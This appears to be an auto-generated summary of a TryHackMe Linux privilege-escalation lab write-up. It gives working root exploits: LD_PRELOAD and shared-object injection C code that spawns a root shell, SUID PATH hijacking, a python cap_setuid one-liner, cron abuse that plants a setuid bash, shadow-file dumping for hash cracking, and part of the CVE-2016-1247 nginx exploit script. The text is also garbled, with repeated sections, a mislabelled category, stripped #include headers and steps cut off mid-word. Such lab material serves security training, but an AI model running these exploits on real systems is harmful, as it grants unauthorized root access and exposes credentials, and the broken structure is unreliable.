# Linux PrivEsc Arena

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7C48BA7BE5856B04`
> Repository: munazzir/Tryhackme-Writeup
> Original path: Linux_PrivEsc_Arena.md
> Source: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/Linux_PrivEsc_Arena.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

1. In command prompt type: cat /etc/passwd 2. Save the output to a file on your attacker machine 3. In command prompt type: cat /etc/shadow 4. Save the output to a file on your attacker machine 5. unshadow and crack with john/hashcat

## Concept

1. In command prompt type: cat /etc/passwd 2. Save the output to a file on your attacker machine 3. In command prompt type: cat /etc/shadow 4. Save the output to a file on your attacker machine 5. unshadow and crack with john/hashcat

## Objective

1. In command prompt type: cat /etc/passwd 2. Save the output to a file on your attacker machine 3. In command prompt type: cat /etc/shadow 4. Save the output to a file on your attacker machine 5. unshadow and crack with john/hashcat

## Prerequisites

- 1. In command prompt type: find / -type f -perm -04000 -ls 2>/dev/null 2. From the output, make note of all the SUID binaries. 3. In command prompt type: strings /usr/local/bin/suid-env 4. From the output, notice the functions used by the binary. Exploitation 1. In command prompt type: echo 'int main() { setgid(0); setuid(0); system("/bin/bash"); return 0; }' > /tmp/service.c 2. In command prompt

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Sudo (LD_PRELOAD)
- SUID (Shared Object Injection)
- CVE-2016-1247
- SUID (Environment Variables #1)

## Tools

curl, strings, file, hashcat, john, strace

## Phases

### privilege_escalation: Sudo (LD_PRELOAD)

1. Open a text editor and type: Exploit Code 2. Save the file as x.c 3. In command prompt type: gcc -fPIC -shared -o /tmp/x.so x.c -nostartfiles 4. In command prompt type: sudo LD_PRELOAD=/tmp/x.so apache2 5. In command prompt type: id

```c++
#include 
#include 
#include 

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

### privilege_escalation: SUID (Shared Object Injection)

1. In command prompt type: find / -type f -perm -04000 -ls 2>/dev/null 2. From the output, make note of all the SUID binaries. 3. In command line type: strace /usr/local/bin/suid-so 2>&1 | grep -i -E "open|access|no such file" 4. From the output, notice that a .so file is missing from a writable directory. Exploitation 5. In command prompt type: mkdir /home/user/.config 6. In command prompt type: cd /home/user/.config 7. Open a text editor and type: 8. Save the file as libcalc.c 9. In command pr

```c++
#include 
#include 

static void inject() __attribute__((constructor));

void inject() {
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
```

**Expected:** output, make note of all the SUID binaries.

### analysis: CVE-2016-1247

/home/user/tool/nginx/nginx-root.sh

```bash
#!/bin/bash
#
# Nginx (Debian-based distros + Gentoo) - Root Privilege Escalation PoC Exploit
# nginxed-root.sh (ver. 1.0)
#
# CVE-2016-1247
#
# Discovered and coded by:
#
# Dawid Golunski
# dawid[at]legalhackers.com
#
# https://legalhackers.com
#
# Follow https://twitter.com/dawid_golunski for updates on this advisory.
#
# ---
# This PoC exploit allows local attackers on Debian-based systems (Debian, Ubuntu
# as well as Gentoo etc.) to escalate their privileges from nginx web server user
# (www-data) to root through unsafe error log handling.
#
# The exploit waits for Nginx server to be restarted or receive a USR1 signal.
# On Debian-based systems the USR1 signal is sent by logrotate (/etc/logrotate.d/nginx)
# script which is called daily by the cron.daily on default installations.
# The restart should take place at 6:25am which is when cron.daily executes.
# Attackers can therefore get a root shell automatically in 24h at most without any admin
# interaction just by letting the exploit run till 6:25am assuming that daily logrotation
# has been configured.
#
#
# Exploit usage:
# ./nginxed-root.sh path_to_nginx_error.log
#
# To trigger logrotation for testing the exploit, you can run the following command:
#
# /usr/sbin/logrotate -vf /etc/logrotate.d/nginx
#
# See the full advisory for details at:
# https://legalhackers.com/advisories/Nginx-Exploit-Deb-Root-PrivEsc-CVE-2016-1247.html
#
# Video PoC:
# https://legalhackers.com/videos/Nginx-Exploit-Deb-Root-PrivEsc-CVE-2016-1247.html
#
#
# Disclaimer:
# For testing purposes only. Do no harm.
#

BACKDOORSH="/bin/bash"
BACKDOORPATH="/tmp/nginxrootsh"
PRIVESCLIB="/tmp/privesclib.so"
PRIVESCSRC="/tmp/privesclib.c"
SUIDBIN="/usr/bin/sudo"

function cleanexit {
        # Cleanup
        echo -e "\n[+] Cleaning up..."
        rm -f $PRIVESCSRC
        rm -f $PRIVESCLIB
        rm -f $ERRORLOG
        touch $ERRORLOG
        if [ -f /etc/ld.so.preload ]; then
                echo -n > /etc/ld.so.preload
        fi
        echo -e "\n[+] Job done. Exiting with code $1 \n"
        exit $1
}

function ctrl_c() {
        echo -e "\n[+] Ctrl+C pressed"
        cleanexit 0
}

#intro

cat 
 -------------------------------
           \
            \          __---__
                    _-       /--______
               __--( /     \ )XXXXXXXXXXX\v.
             .-XXX(   O   O  )XXXXXXXXXXXXXXX-
            /XXX(       U     )        XXXXXXX\
          /XXXXX(              )--_  XXXXXXXXXXX\
         /XXXXX/ (      O     )   XXXXXX   \XXXXX\
         XXXXX/   /            XXXXXX   \__ \XXXXX
         XXXXXX__/          XXXXXX         \__---->
 ---___  XXX__/          XXXXXX      \__         /
   \-  --__/   ___/\  XXXXXX            /  ___--/=
    \-\    ___/    XXXXXX              '--- XXXXXX
       \-\/XXX\ XXXXXX                      /XXXXX
         \XXXXXXXXX   \                    /XXXXX/
          \XXXXXX      >                 _/XXXXX
```

### privilege_escalation: SUID (Environment Variables #1)

1. In command prompt type: find / -type f -perm -04000 -ls 2>/dev/null 2. From the output, make note of all the SUID binaries. 3. In command prompt type: strings /usr/local/bin/suid-env 4. From the output, notice the functions used by the binary. Exploitation 1. In command prompt type: echo 'int main() { setgid(0); setuid(0); system("/bin/bash"); return 0; }' > /tmp/service.c 2. In command prompt type: gcc /tmp/service.c -o /tmp/service 3. In command prompt type: export PATH=/tmp:$PATH 4. In com

Documented artifact:
809081   40 -rwsr-xr-x   1 root     root        37552 Feb 15  2011 /usr/bin/chsh
812578  172 -rwsr-xr-x   2 root     root       168136 Jan  5  2016 /usr/bin/sudo
810173   36 -rwsr-xr-x   1 root     root        32808 Feb 15  2011 /usr/bin/newgrp
812578  172 -rwsr-xr-x   2 root     root       168136 Jan  5  2016 /usr/bin/sudoedit
809078   64 -rwsr-xr-x   1 root     root        60208 Feb 15  2011 /usr/bin/gpasswd
809077   40 -rwsr-xr-x   1 root     root        39856 Feb 15  2011 /usr/bin/chfn
816078   12 -rwsr-sr-x   1 root     staff        9861 May 14  2017 /usr/local/bin/suid-so
816762    8 -rwsr-sr-x   1 root     staff        6883 May 14  2017 /usr/local/bin/suid-env
816764    8 -rwsr-sr-x   1 root     staff        6899 May 14  2017 /usr/local/bin/suid-env2
815723  948 -rwsr-xr-x   1 root     root       963691 May 13  2017 /usr/sbin/exim-4.84-3
832517    8 -rwsr-xr-x   1 root     root         6776 Dec 19  2010 /usr/lib/eject/dmcrypt-get-device
832743  212 -rwsr-x

**Expected:** output, make note of all the SUID binaries.

### privilege_escalation: SUID (Environment Variables #1) (command 2)

1. In command prompt type: find / -type f -perm -04000 -ls 2>/dev/null 2. From the output, make note of all the SUID binaries. 3. In command prompt type: strings /usr/local/bin/suid-env 4. From the output, notice the functions used by the binary. Exploitation 1. In command prompt type: echo 'int main() { setgid(0); setuid(0); system("/bin/bash"); return 0; }' > /tmp/service.c 2. In command prompt type: gcc /tmp/service.c -o /tmp/service 3. In command prompt type: export PATH=/tmp:$PATH 4. In com

```bash
/lib64/ld-linux-x86-64.so.2
5q;Xq
__gmon_start__
libc.so.6
setresgid
setresuid
system
__libc_start_main
GLIBC_2.2.5
fff.
fffff.
l$ L
t$(L
|$0H
service apache2 start
```

**Expected:** output, make note of all the SUID binaries.

### privilege_escalation: SUID (Environment Variables #2)

1. In command prompt type: find / -type f -perm -04000 -ls 2>/dev/null 2. From the output, make note of all the SUID binaries. 3. In command prompt type: strings /usr/local/bin/suid-env2

Documented artifact:
809081   40 -rwsr-xr-x   1 root     root        37552 Feb 15  2011 /usr/bin/chsh
812578  172 -rwsr-xr-x   2 root     root       168136 Jan  5  2016 /usr/bin/sudo
810173   36 -rwsr-xr-x   1 root     root        32808 Feb 15  2011 /usr/bin/newgrp
812578  172 -rwsr-xr-x   2 root     root       168136 Jan  5  2016 /usr/bin/sudoedit
809078   64 -rwsr-xr-x   1 root     root        60208 Feb 15  2011 /usr/bin/gpasswd
809077   40 -rwsr-xr-x   1 root     root        39856 Feb 15  2011 /usr/bin/chfn
816078   12 -rwsr-sr-x   1 root     staff        9861 May 14  2017 /usr/local/bin/suid-so
816762    8 -rwsr-sr-x   1 root     staff        6883 May 14  2017 /usr/local/bin/suid-env
816764    8 -rwsr-sr-x   1 root     staff        6899 May 14  2017 /usr/local/bin/suid-env2
815723  948 -rwsr-xr-x   1 root     root       963691 May 13  2017 /usr/sbin/exim-4.84-3
832517    8 -rwsr-xr-x   1 root     root         6776 Dec 19  2010 /usr/lib/eject/dmcrypt-get-device
832743  212 -rwsr-xr-x   1 root     root       212128 Apr  2  2014 /usr/lib/openssh/ssh-keysign
812623   12 -rwsr-xr-x   1 root     root        10592 Feb 15  2016 /usr/lib/pt_chown
473324   36 -rwsr-xr-x   1 root     root        36640 Oct 14

**Expected:** output, make note of all the SUID binaries.

### privilege_escalation: SUID (Environment Variables #2) (command 2)

1. In command prompt type: find / -type f -perm -04000 -ls 2>/dev/null 2. From the output, make note of all the SUID binaries. 3. In command prompt type: strings /usr/local/bin/suid-env2

```bash
/lib64/ld-linux-x86-64.so.2
__gmon_start__
libc.so.6
setresgid
setresuid
system
__libc_start_main
GLIBC_2.2.5
fff.
fffff.
l$ L
t$(L
|$0H
/usr/sbin/service apache2 start
```

**Expected:** output, make note of all the SUID binaries.

### analysis: Capabilities

1. In command prompt type: getcap -r / 2>/dev/null 2. From the output, notice the value of the “cap_setuid” capability. Explotation 1. In command prompt type: /usr/bin/python2.6 -c 'import os; os.setuid(0); os.system("/bin/bash")'

```bash
/usr/bin/python2.6 = cap_setuid+ep
```

**Expected:** output, notice the value of the “cap_setuid” capability.

### analysis: Cron (Path)

1. In command prompt type: cat /etc/crontab 2. From the output, notice the value of the “PATH” variable. Exploitation 1. In command prompt type: echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh 2. In command prompt type: chmod +x /home/user/overwrite.sh 3. Wait 1 minute for the Bash script to execute. 4. In command prompt type: /tmp/bash -p 5. In command prompt type: id

**Expected:** * * * * * root overwrite.sh
* * * * * root /usr/local/bin/compress.sh

## Source

- Repository: `munazzir/Tryhackme-Writeup`
- Path: `Linux_PrivEsc_Arena.md`
- Commit: `f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e`
- URL: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/Linux_PrivEsc_Arena.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
